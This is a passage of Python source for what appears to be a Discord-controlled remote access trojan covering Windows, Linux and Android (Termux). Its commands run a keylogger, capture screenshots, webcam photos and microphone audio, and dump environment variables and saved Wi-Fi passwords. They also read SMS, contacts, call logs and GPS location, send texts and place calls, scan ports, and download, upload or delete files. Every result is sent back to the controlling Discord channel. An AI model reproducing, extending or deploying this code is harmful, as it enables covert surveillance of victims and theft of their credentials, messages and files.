    if not is_ctrl(ctx): return
    e = "\n".join(f"{k}={v}" for k, v in os.environ.items())
    with open('env.txt', 'w', encoding='utf-8') as f: f.write(e)
    await ctx.send(file=discord.File('env.txt'))
    os.remove('env.txt')

@bot.command(name='services')
async def services(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    o = run_cmd('sc query state= running')
    if o:
        with open('services.txt', 'w') as f: f.write(o)
        await ctx.send(file=discord.File('services.txt'))
        os.remove('services.txt')
    else: await ctx.send("❌ Failed")

@bot.command(name='drivers')
async def drivers(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    o = run_cmd('driverquery')
    if o:
        with open('drivers.txt', 'w') as f: f.write(o)
        await ctx.send(file=discord.File('drivers.txt'))
        os.remove('drivers.txt')
    else: await ctx.send("❌ Failed")

@bot.command(name='uptime')
async def uptime(ctx):
    if not is_ctrl(ctx): return
    boot = datetime.fromtimestamp(psutil.boot_time())
    uptime = datetime.now() - boot
    await ctx.send(f"⏱️ Uptime: `{str(uptime).split('.')[0]}`\n🔌 Boot: `{boot.strftime('%Y-%m-%d %H:%M:%S')}`")

@bot.command(name='hostname')
async def hostname(ctx):
    if not is_ctrl(ctx): return
    await ctx.send(f"🏠 Hostname: `{socket.gethostname()}`")

@bot.command(name='whoami')
async def whoami(ctx):
    if not is_ctrl(ctx): return
    try: user = os.getlogin()
    except: user = os.environ.get('USER', os.environ.get('USERNAME', 'Unknown'))
    await ctx.send(f"👤 User: `{user}`\n🏠 Home: `{PLATFORM.home_dir}`")

@bot.command(name='exit', aliases=['quit', 'die', 'stop', 'bye'])
async def exit_bot(ctx):
    if not is_ctrl(ctx): return
    await ctx.send("👋 Goodbye!")
    await bot.close()
    sys.exit(0)

# ==================== SURVEILLANCE COMMANDS ====================
@bot.command(name='screenshot', aliases=['ss', 'screen', 'capture'])
async def screenshot(ctx):
    if not is_ctrl(ctx): return
    try:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = os.path.join(PLATFORM.temp_dir, f'ss_{ts}.png')
        if PLATFORM.is_termux:
            subprocess.run(['termux-screenshot', '-f', path], capture_output=True, timeout=15)
            if os.path.exists(path):
                await ctx.send(file=discord.File(path))
                os.remove(path)
            else: await ctx.send("❌ Failed. Check Termux:API")
        else:
            from PIL import ImageGrab
            ss = ImageGrab.grab()
            buf = io.BytesIO()
            ss.save(buf, format='PNG')
            buf.seek(0)
            await ctx.send(file=discord.File(buf, filename=f'ss_{ts}.png'))
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='webcam', aliases=['cam', 'front', 'frontcam', 'selfie'])
async def webcam_front(ctx):
    if not is_ctrl(ctx): return
    try:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = os.path.join(PLATFORM.temp_dir, f'front_{ts}.jpg')
        if PLATFORM.is_termux:
            subprocess.run(['termux-camera-photo', '-c', '1', path], capture_output=True, timeout=20)
            await asyncio.sleep(2)
            if os.path.exists(path):
                await ctx.send(file=discord.File(path))
                os.remove(path)
            else: await ctx.send("❌ Front camera failed")
        else:
            import cv2
            cap = cv2.VideoCapture(1)
            if not cap.isOpened(): cap = cv2.VideoCapture(0)
            for _ in range(10): cap.read()
            ret, frame = cap.read()
            cap.release()
            if ret:
                cv2.imwrite(path, frame)
                await ctx.send(file=discord.File(path))
                os.remove(path)
            else: await ctx.send("❌ Camera failed")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='backweb', aliases=['back', 'backcam', 'rear', 'rearcam'])
async def webcam_back(ctx):
    if not is_ctrl(ctx): return
    try:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = os.path.join(PLATFORM.temp_dir, f'back_{ts}.jpg')
        if PLATFORM.is_termux:
            subprocess.run(['termux-camera-photo', '-c', '0', path], capture_output=True, timeout=20)
            await asyncio.sleep(2)
            if os.path.exists(path):
                await ctx.send(file=discord.File(path))
                os.remove(path)
            else: await ctx.send("❌ Back camera failed")
        else:
            import cv2
            cap = cv2.VideoCapture(0)
            for _ in range(10): cap.read()
            ret, frame = cap.read()
            cap.release()
            if ret:
                cv2.imwrite(path, frame)
                await ctx.send(file=discord.File(path))
                os.remove(path)
            else: await ctx.send("❌ Camera failed")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='microphone', aliases=['mic', 'record', 'audio', 'listen'])
async def microphone(ctx, duration: int = 10):
    if not is_ctrl(ctx): return
    try:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = os.path.join(PLATFORM.temp_dir, f'audio_{ts}.wav')
        await ctx.send(f"🎤 Recording {duration}s...")
        if PLATFORM.is_termux:
            subprocess.run(['termux-microphone-record', '-f', path, '-l', str(duration)], capture_output=True)
            await asyncio.sleep(duration + 2)
            subprocess.run(['termux-microphone-record', '-q'], capture_output=True)
            if os.path.exists(path):
                await ctx.send(file=discord.File(path))
                os.remove(path)
            else: await ctx.send("❌ Recording failed")
        else:
            import sounddevice as sd
            from scipy.io.wavfile import write
            fs = 44100
            rec = sd.rec(int(duration * fs), samplerate=fs, channels=2)
            sd.wait()
            write(path, fs, rec)
            await ctx.send(file=discord.File(path))
            os.remove(path)
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='clipboard', aliases=['cb', 'paste', 'getclip'])
async def clipboard(ctx):
    if not is_ctrl(ctx): return
    try:
        if PLATFORM.is_termux:
            r = subprocess.run(['termux-clipboard-get'], capture_output=True, text=True, timeout=10)
            c = r.stdout if r.returncode == 0 else "[Failed]"
        elif PLATFORM.is_windows:
            import win32clipboard
            win32clipboard.OpenClipboard()
            try: c = win32clipboard.GetClipboardData()
            except: c = "[Empty]"
            finally: win32clipboard.CloseClipboard()
        else:
            r = subprocess.run(['xclip', '-selection', 'clipboard', '-o'], capture_output=True, text=True)
            c = r.stdout if r.returncode == 0 else "[Failed]"
        if len(c) > 1900:
            with open('clipboard.txt', 'w') as f: f.write(c)
            await ctx.send(file=discord.File('clipboard.txt'))
            os.remove('clipboard.txt')
        else: await ctx.send(f"📋 Clipboard:\n```\n{c[:1900]}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='setclipboard', aliases=['setcb', 'copyclip'])
async def setclipboard(ctx, *, text: str):
    if not is_ctrl(ctx): return
    try:
        if PLATFORM.is_termux:
            p = subprocess.Popen(['termux-clipboard-set'], stdin=subprocess.PIPE)
            p.communicate(input=text.encode())
        elif PLATFORM.is_windows:
            import win32clipboard
            win32clipboard.OpenClipboard()
            win32clipboard.EmptyClipboard()
            win32clipboard.SetClipboardText(text)
            win32clipboard.CloseClipboard()
        else:
            p = subprocess.Popen(['xclip', '-selection', 'clipboard'], stdin=subprocess.PIPE)
            p.communicate(input=text.encode())
        await ctx.send("✅ Clipboard set")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='keylogger', aliases=['kl', 'keys'])
async def keylogger_cmd(ctx, action: str = "status"):
    if not is_ctrl(ctx): return
    global keylogger_active, keylog_buffer
    action = action.lower()
    if action == "start":
        start_keylogger()
        await ctx.send("⌨️ Keylogger started")
    elif action == "stop":
        stop_keylogger()
        await ctx.send("⌨️ Keylogger stopped")
    elif action == "dump" or action == "get":
        if keylog_buffer:
            log = ''.join(keylog_buffer)
            if len(log) > 1900:
                with open('keylog.txt', 'w') as f: f.write(log)
                await ctx.send(file=discord.File('keylog.txt'))
                os.remove('keylog.txt')
            else: await ctx.send(f"```\n{log}\n```")
            keylog_buffer = []
        else: await ctx.send("📭 No keystrokes")
    elif action == "clear":
        keylog_buffer = []
        await ctx.send("🗑️ Cleared")
    elif action == "status":
        status = "🟢 Running" if keylogger_active else "🔴 Stopped"
        await ctx.send(f"⌨️ Keylogger: {status}\n📝 Buffer: {len(keylog_buffer)} keys")

@bot.command(name='activewindow', aliases=['window', 'focus'])
async def activewindow(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    try:
        import ctypes
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        length = ctypes.windll.user32.GetWindowTextLengthW(hwnd) + 1
        buf = ctypes.create_unicode_buffer(length)
        ctypes.windll.user32.GetWindowTextW(hwnd, buf, length)
        await ctx.send(f"🪟 Active Window: `{buf.value}`")
    except Exception as e: await ctx.send(f"❌ {e}")

# ==================== FILE COMMANDS ====================
@bot.command(name='pwd', aliases=['cwd', 'whereami'])
async def pwd(ctx):
    if not is_ctrl(ctx): return
    await ctx.send(f"📁 `{os.getcwd()}`")

@bot.command(name='cd', aliases=['chdir'])
async def cd(ctx, *, path: str = "~"):
    if not is_ctrl(ctx): return
    try:
        os.chdir(os.path.expanduser(path))
        await ctx.send(f"📁 `{os.getcwd()}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='ls', aliases=['dir', 'list', 'files'])
async def ls(ctx, path: str = "."):
    if not is_ctrl(ctx): return
    try:
        items = []
        for item in sorted(os.listdir(os.path.expanduser(path))):
            fp = os.path.join(path, item)
            try:
                if os.path.isdir(fp): items.append(f"📁 {item}/")
                else: items.append(f"📄 {item} ({format_size(os.path.getsize(fp))})")
            except: items.append(f"❓ {item}")
        o = "\n".join(items[:50])
        if len(o) > 1900:
            with open('ls.txt', 'w') as f: f.write("\n".join(items))
            await ctx.send(file=discord.File('ls.txt'))
            os.remove('ls.txt')
        else: await ctx.send(f"```\n{o if o else '[Empty]'}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='tree')
async def tree(ctx, path: str = ".", depth: int = 2):
    if not is_ctrl(ctx): return
    try:
        output = []
        def walk(p, prefix="", d=0):
            if d >= depth: return
            try: items = sorted(os.listdir(p))[:20]
            except: return
            for i, item in enumerate(items):
                is_last = i == len(items) - 1
                output.append(f"{prefix}{'└── ' if is_last else '├── '}{item}")
                fp = os.path.join(p, item)
                if os.path.isdir(fp): walk(fp, prefix + ('    ' if is_last else '│   '), d + 1)
        output.append(path)
        walk(os.path.expanduser(path))
        text = "\n".join(output[:100])
        if len(text) > 1900:
            with open('tree.txt', 'w') as f: f.write("\n".join(output))
            await ctx.send(file=discord.File('tree.txt'))
            os.remove('tree.txt')
        else: await ctx.send(f"```\n{text}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='download', aliases=['dl', 'get', 'grab'])
async def download(ctx, *, filepath: str):
    if not is_ctrl(ctx): return
    try:
        fp = os.path.expanduser(filepath)
        if os.path.exists(fp):
            size = os.path.getsize(fp)
            if size < 25 * 1024 * 1024:
                await ctx.send(f"📦 Downloading `{os.path.basename(fp)}` ({format_size(size)})...")
                await ctx.send(file=discord.File(fp))
            else: await ctx.send(f"❌ Too large: {format_size(size)} (max 25MB)")
        else: await ctx.send("❌ File not found")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='upload', aliases=['ul', 'put', 'send'])
async def upload(ctx, path: str = None):
    if not is_ctrl(ctx): return
    if not ctx.message.attachments: await ctx.send("❌ Attach a file"); return
    try:
        a = ctx.message.attachments[0]
        save = path or os.path.join(os.getcwd(), a.filename)
        await a.save(os.path.expanduser(save))
        await ctx.send(f"✅ Saved to `{save}` ({format_size(a.size)})")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='cat', aliases=['read', 'view', 'type', 'show'])
async def cat(ctx, *, filepath: str):
    if not is_ctrl(ctx): return
    try:
        with open(os.path.expanduser(filepath), 'r', errors='ignore') as f: c = f.read()
        if len(c) > 1900:
            with open('content.txt', 'w') as f: f.write(c)
            await ctx.send(file=discord.File('content.txt'))
            os.remove('content.txt')
        else: await ctx.send(f"```\n{c if c else '[Empty]'}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='write', aliases=['echo', 'save'])
async def write(ctx, filepath: str, *, content: str):
    if not is_ctrl(ctx): return
    try:
        with open(os.path.expanduser(filepath), 'w') as f: f.write(content)
        await ctx.send(f"✅ Written to `{filepath}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='delete', aliases=['rm', 'del', 'remove', 'erase'])
async def delete(ctx, *, path: str):
    if not is_ctrl(ctx): return
    try:
        p = os.path.expanduser(path)
        if os.path.isfile(p): os.remove(p); await ctx.send("✅ Deleted file")
        elif os.path.isdir(p): shutil.rmtree(p); await ctx.send("✅ Deleted folder")
        else: await ctx.send("❌ Not found")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='copy', aliases=['cp'])
async def copy(ctx, src: str, dst: str):
    if not is_ctrl(ctx): return
    try:
        src, dst = os.path.expanduser(src), os.path.expanduser(dst)
        if os.path.isfile(src): shutil.copy2(src, dst)
        else: shutil.copytree(src, dst)
        await ctx.send(f"✅ Copied to `{dst}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='move', aliases=['mv', 'rename'])
async def move(ctx, src: str, dst: str):
    if not is_ctrl(ctx): return
    try:
        shutil.move(os.path.expanduser(src), os.path.expanduser(dst))
        await ctx.send(f"✅ Moved to `{dst}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='search', aliases=['find', 'locate'])
async def search(ctx, pattern: str, path: str = "."):
    if not is_ctrl(ctx): return
    try:
        matches = []
        for r, d, fs in os.walk(os.path.expanduser(path)):
            for f in fs:
                if pattern.lower() in f.lower():
                    matches.append(os.path.join(r, f))
                    if len(matches) >= 50: break
            if len(matches) >= 50: break
        if matches:
            o = "\n".join(matches)
            if len(o) > 1900:
                with open('search.txt', 'w') as f: f.write(o)
                await ctx.send(file=discord.File('search.txt'))
                os.remove('search.txt')
            else: await ctx.send(f"```\n{o}\n```")
        else: await ctx.send("❌ No matches")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='zip', aliases=['compress'])
async def zip_files(ctx, output: str, *, files: str):
    if not is_ctrl(ctx): return
    try:
        file_list = files.split()
        with zipfile.ZipFile(output, 'w', zipfile.ZIP_DEFLATED) as zf:
            for f in file_list:
                f = os.path.expanduser(f)
                if os.path.isfile(f): zf.write(f)
                elif os.path.isdir(f):
                    for root, dirs, files_in in os.walk(f):
                        for file_in in files_in: zf.write(os.path.join(root, file_in))
        await ctx.send(f"✅ Created `{output}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='unzip', aliases=['extract'])
async def unzip_file(ctx, zippath: str, dest: str = "."):
    if not is_ctrl(ctx): return
    try:
        with zipfile.ZipFile(os.path.expanduser(zippath), 'r') as zf: zf.extractall(os.path.expanduser(dest))
        await ctx.send(f"✅ Extracted to `{dest}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='size', aliases=['filesize', 'dirsize'])
async def size(ctx, *, path: str):
    if not is_ctrl(ctx): return
    try:
        p = os.path.expanduser(path)
        if os.path.isfile(p): s = os.path.getsize(p)
        else: s = sum(os.path.getsize(os.path.join(r, f)) for r, d, fs in os.walk(p) for f in fs)
        await ctx.send(f"📊 Size: `{format_size(s)}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='mkdir', aliases=['makedir', 'createdir'])
async def mkdir(ctx, *, path: str):
    if not is_ctrl(ctx): return
    try:
        os.makedirs(os.path.expanduser(path), exist_ok=True)
        await ctx.send(f"✅ Created `{path}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='touch', aliases=['create', 'newfile'])
async def touch(ctx, *, path: str):
    if not is_ctrl(ctx): return
    try:
        Path(os.path.expanduser(path)).touch()
        await ctx.send(f"✅ Created `{path}`")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='hash', aliases=['checksum', 'md5', 'sha256'])
async def hash_file(ctx, *, filepath: str):
    if not is_ctrl(ctx): return
    try:
        fp = os.path.expanduser(filepath)
        md5 = hashlib.md5()
        sha256 = hashlib.sha256()
        with open(fp, 'rb') as f:
            for chunk in iter(lambda: f.read(4096), b""):
                md5.update(chunk)
                sha256.update(chunk)
        await ctx.send(f"📄 `{os.path.basename(filepath)}`\n**MD5:** `{md5.hexdigest()}`\n**SHA256:** `{sha256.hexdigest()}`")
    except Exception as e: await ctx.send(f"❌ {e}")

# ==================== NETWORK COMMANDS ====================
@bot.command(name='ipconfig', aliases=['ifconfig', 'ip', 'netinfo'])
async def ipconfig(ctx):
    if not is_ctrl(ctx): return
    try:
        if PLATFORM.is_windows: o = subprocess.check_output('ipconfig /all', shell=True)
        else:
            try: o = subprocess.check_output(['ip', 'addr'])
            except: o = subprocess.check_output(['ifconfig'])
        o = safe_decode(o)
        with open('network.txt', 'w') as f: f.write(o)
        await ctx.send(file=discord.File('network.txt'))
        os.remove('network.txt')
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='publicip', aliases=['myip', 'whereami', 'externalip'])
async def publicip(ctx):
    if not is_ctrl(ctx): return
    try:
        r = requests.get('http://ip-api.com/json/?fields=66846719', timeout=10).json()
        e = discord.Embed(title="🌐 Public IP Information", color=0x3498db)
        e.add_field(name="IP", value=f"`{r.get('query')}`", inline=True)
        e.add_field(name="Country", value=f"`{r.get('country')}`", inline=True)
        e.add_field(name="City", value=f"`{r.get('city')}`", inline=True)
        e.add_field(name="ISP", value=f"`{r.get('isp')}`", inline=True)
        e.add_field(name="Timezone", value=f"`{r.get('timezone')}`", inline=True)
        e.add_field(name="VPN/Proxy", value=f"`{r.get('proxy') or r.get('hosting')}`", inline=True)
        lat, lon = r.get('lat'), r.get('lon')
        if lat and lon: e.add_field(name="🗺️ Map", value=f"[Google Maps](https://www.google.com/maps?q={lat},{lon})", inline=False)
        await ctx.send(embed=e)
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='ping')
async def ping(ctx, host: str, count: int = 4):
    if not is_ctrl(ctx): return
    try:
        if PLATFORM.is_windows: cmd = f'ping -n {count} {host}'
        else: cmd = f'ping -c {count} {host}'
        o = subprocess.check_output(cmd, shell=True, timeout=30)
        await ctx.send(f"```\n{safe_decode(o)[:1900]}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='portscan', aliases=['scan', 'nmap'])
async def portscan(ctx, host: str, port_range: str = "1-100"):
    if not is_ctrl(ctx): return
    try:
        start, end = map(int, port_range.split('-'))
        await ctx.send(f"🔍 Scanning {host}:{start}-{end}...")
        open_ports = []
        for port in range(start, min(end + 1, start + 100)):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                if sock.connect_ex((host, port)) == 0: open_ports.append(port)
                sock.close()
            except: pass
        if open_ports: await ctx.send(f"✅ Open ports: `{', '.join(map(str, open_ports))}`")
        else: await ctx.send("❌ No open ports found")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='connections', aliases=['netstat', 'conns', 'sockets'])
async def connections(ctx):
    if not is_ctrl(ctx): return
    try:
        conns = []
        for c in psutil.net_connections(kind='inet'):
            try:
                la = f"{c.laddr.ip}:{c.laddr.port}" if c.laddr else "N/A"
                ra = f"{c.raddr.ip}:{c.raddr.port}" if c.raddr else "N/A"
                conns.append(f"{c.status:12} | {la:21} | {ra}")
            except: pass
        o = f"{'STATUS':12} | {'LOCAL':21} | REMOTE\n" + "-" * 60 + "\n" + "\n".join(conns[:40])
        if len(o) > 1900:
            with open('conns.txt', 'w') as f: f.write(o)
            await ctx.send(file=discord.File('conns.txt'))
            os.remove('conns.txt')
        else: await ctx.send(f"```\n{o}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='wifipasswords', aliases=['wifipw', 'wifi'])
async def wifipasswords(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    try:
        profiles = subprocess.check_output('netsh wlan show profiles', shell=True)
        names = re.findall(r"All User Profile\s*:\s*(.*)", safe_decode(profiles))
        o = "📶 WiFi Passwords\n\n"
        for name in names:
            name = name.strip()
            try:
                details = subprocess.check_output(f'netsh wlan show profile "{name}" key=clear', shell=True)
                pwd = re.search(r"Key Content\s*:\s*(.*)", safe_decode(details))
                pwd = pwd.group(1).strip() if pwd else "[Open]"
                o += f"**{name}**: `{pwd}`\n"
            except: o += f"**{name}**: `[Error]`\n"
        if len(o) > 1900:
            with open('wifi.txt', 'w') as f: f.write(o)
            await ctx.send(file=discord.File('wifi.txt'))
            os.remove('wifi.txt')
        else: await ctx.send(o)
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='arp')
async def arp(ctx):
    if not is_ctrl(ctx): return
    try:
        if PLATFORM.is_windows: o = subprocess.check_output('arp -a', shell=True)
        else: o = subprocess.check_output(['arp', '-a'])
        await ctx.send(f"```\n{safe_decode(o)[:1900]}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='dns', aliases=['nslookup', 'resolve'])
async def dns(ctx, domain: str):
    if not is_ctrl(ctx): return
    try:
        o = subprocess.check_output(['nslookup', domain], timeout=10)
        await ctx.send(f"```\n{safe_decode(o)[:1900]}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='traceroute', aliases=['tracert', 'trace'])
async def traceroute(ctx, host: str):
    if not is_ctrl(ctx): return
    try:
        await ctx.send(f"🔍 Tracing route to {host}...")
        if PLATFORM.is_windows: o = subprocess.check_output(f'tracert -h 15 {host}', shell=True, timeout=60)
        else: o = subprocess.check_output(['traceroute', '-m', '15', host], timeout=60)
        with open('trace.txt', 'w') as f: f.write(safe_decode(o))
        await ctx.send(file=discord.File('trace.txt'))
        os.remove('trace.txt')
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='downloadurl', aliases=['wget', 'curl', 'fetch'])
async def downloadurl(ctx, url: str, savepath: str = None):
    if not is_ctrl(ctx): return
    try:
        if savepath is None: savepath = os.path.join(os.getcwd(), url.split('/')[-1].split('?')[0] or 'downloaded_file')
        await ctx.send(f"📥 Downloading from `{url}`...")
        r = requests.get(url, timeout=60, stream=True)
        with open(os.path.expanduser(savepath), 'wb') as f:
            for chunk in r.iter_content(chunk_size=8192): f.write(chunk)
        await ctx.send(f"✅ Saved to `{savepath}` ({format_size(os.path.getsize(savepath))})")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='hosts')
async def hosts(ctx):
    if not is_ctrl(ctx): return
    try:
        if PLATFORM.is_windows: path = r'C:\Windows\System32\drivers\etc\hosts'
        else: path = '/etc/hosts'
        with open(path, 'r') as f: c = f.read()
        await ctx.send(f"```\n{c[:1900]}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

# ==================== ANDROID COMMANDS ====================
@bot.command(name='battery', aliases=['bat', 'power'])
async def battery(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    r = run_termux(['termux-battery-status'])
    if r:
        d = json.loads(r)
        e = discord.Embed(title="🔋 Battery Status", color=0x4CAF50)
        e.add_field(name="Level", value=f"`{d.get('percentage', 'N/A')}%`", inline=True)
        e.add_field(name="Status", value=f"`{d.get('status', 'N/A')}`", inline=True)
        e.add_field(name="Health", value=f"`{d.get('health', 'N/A')}`", inline=True)
        e.add_field(name="Plugged", value=f"`{d.get('plugged', 'N/A')}`", inline=True)
        e.add_field(name="Temperature", value=f"`{d.get('temperature', 'N/A')}°C`", inline=True)
        await ctx.send(embed=e)
    else: await ctx.send("❌ Install Termux:API app")

@bot.command(name='location', aliases=['loc', 'gps', 'coordinates'])
async def location(ctx, provider: str = "gps"):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    await ctx.send(f"📍 Getting location ({provider})...")
    r = run_termux(['termux-location', '-p', provider], timeout=30)
    if r:
        d = json.loads(r)
        lat, lon = d.get('latitude', 'N/A'), d.get('longitude', 'N/A')
        e = discord.Embed(title="📍 Device Location", color=0x2196F3)
        e.add_field(name="Latitude", value=f"`{lat}`", inline=True)
        e.add_field(name="Longitude", value=f"`{lon}`", inline=True)
        e.add_field(name="Accuracy", value=f"`{d.get('accuracy', 'N/A')}m`", inline=True)
        e.add_field(name="Altitude", value=f"`{d.get('altitude', 'N/A')}m`", inline=True)
        e.add_field(name="Speed", value=f"`{d.get('speed', 'N/A')} m/s`", inline=True)
        if lat != 'N/A' and lon != 'N/A': e.add_field(name="🗺️ Map", value=f"[Open in Google Maps](https://www.google.com/maps?q={lat},{lon})", inline=False)
        await ctx.send(embed=e)
    else: await ctx.send("❌ Enable GPS and check permissions")

@bot.command(name='sms', aliases=['sms_list', 'messages', 'texts'])
async def sms(ctx, limit: int = 20):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    r = run_termux(['termux-sms-list', '-l', str(limit)], timeout=20)
    if r:
        msgs = json.loads(r)
        o = "📱 **SMS Messages**\n\n"
        for m in msgs[:20]:
            o += f"**From:** `{m.get('number', '?')}`\n**Date:** `{m.get('received', '?')}`\n```{m.get('body', '')[:150]}```\n"
        if len(o) > 1900:
            with open('sms.txt', 'w') as f: f.write(o)
            await ctx.send(file=discord.File('sms.txt'))
            os.remove('sms.txt')
        else: await ctx.send(o)
    else: await ctx.send("❌ Check SMS permissions")

@bot.command(name='sendsms', aliases=['sms_send', 'text'])
async def sendsms(ctx, number: str, *, message: str):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    r = subprocess.run(['termux-sms-send', '-n', number, message], capture_output=True, text=True)
    if r.returncode == 0: await ctx.send(f"✅ SMS sent to `{number}`")
    else: await ctx.send(f"❌ Failed: {r.stderr}")

@bot.command(name='contacts', aliases=['contact_list', 'phonebook'])
async def contacts(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    r = run_termux(['termux-contact-list'], timeout=30)
    if r:
        cl = json.loads(r)
        o = "📇 **Contacts**\n\n"
        for c in cl[:50]: o += f"**{c.get('name', '?')}**: `{c.get('number', '?')}`\n"
        if len(o) > 1900:
            with open('contacts.txt', 'w') as f: f.write(o)
            await ctx.send(file=discord.File('contacts.txt'))
            os.remove('contacts.txt')
        else: await ctx.send(o)
    else: await ctx.send("❌ Check permissions")

@bot.command(name='call', aliases=['dial', 'phone'])
async def call(ctx, number: str):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['termux-telephony-call', number], capture_output=True)
    await ctx.send(f"📞 Calling `{number}`...")

@bot.command(name='calllog', aliases=['calls', 'callhistory'])
async def calllog(ctx, limit: int = 20):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    r = run_termux(['termux-call-log', '-l', str(limit)], timeout=20)
    if r:
        logs = json.loads(r)
        o = "📞 **Call Log**\n\n"
        for l in logs[:20]: o += f"**{l.get('name', 'Unknown')}** (`{l.get('number', '?')}`)\n`{l.get('type', '?')}` - `{l.get('date', '?')}`\n\n"
        if len(o) > 1900:
            with open('calls.txt', 'w') as f: f.write(o)
            await ctx.send(file=discord.File('calls.txt'))
            os.remove('calls.txt')
        else: await ctx.send(o)
    else: await ctx.send("❌ Failed")

@bot.command(name='vibrate', aliases=['vib', 'buzz'])
async def vibrate(ctx, ms: int = 500):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['termux-vibrate', '-d', str(ms)], capture_output=True)
    await ctx.send(f"📳 Vibrated {ms}ms")

@bot.command(name='toast')
async def toast(ctx, *, message: str):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['termux-toast', message], capture_output=True)
    await ctx.send("✅ Toast shown")

@bot.command(name='notification', aliases=['notify', 'alert'])
async def notification(ctx, *, content: str):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    if '|' in content: title, body = content.split('|', 1)
    else: title, body = "Notification", content
    subprocess.run(['termux-notification', '-t', title.strip(), '-c', body.strip()], capture_output=True)
    await ctx.send("✅ Notification sent")

@bot.command(name='torch', aliases=['flashlight', 'flash', 'light'])
async def torch(ctx, state: str = "on"):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['termux-torch', state.lower()], capture_output=True)
    await ctx.send(f"🔦 Torch {state}")

@bot.command(name='brightness', aliases=['bright', 'screen'])
async def brightness(ctx, level: int):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['termux-brightness', str(max(0, min(255, level)))], capture_output=True)
    await ctx.send(f"💡 Brightness: {level}")

@bot.command(name='volume', aliases=['vol', 'sound'])
async def volume(ctx, stream: str, level: int):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['termux-volume', stream, str(level)], capture_output=True)
    await ctx.send(f"🔊 {stream}: {level}")

@bot.command(name='wifiinfo', aliases=['wificonnection'])
async def wifiinfo(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    r = run_termux(['termux-wifi-connectioninfo'])
    if r:
        d = json.loads(r)
        e = discord.Embed(title="📶 WiFi Info", color=0x4CAF50)
        e.add_field(name="SSID", value=f"`{d.get('ssid', 'N/A')}`", inline=True)
        e.add_field(name="BSSID", value=f"`{d.get('bssid', 'N/A')}`", inline=True)
        e.add_field(name="IP", value=f"`{d.get('ip', 'N/A')}`", inline=True)
        e.add_field(name="Speed", value=f"`{d.get('link_speed', 'N/A')} Mbps`", inline=True)
        e.add_field(name="Signal", value=f"`{d.get('rssi', 'N/A')} dBm`", inline=True)
        e.add_field(name="Frequency", value=f"`{d.get('frequency', 'N/A')} MHz`", inline=True)
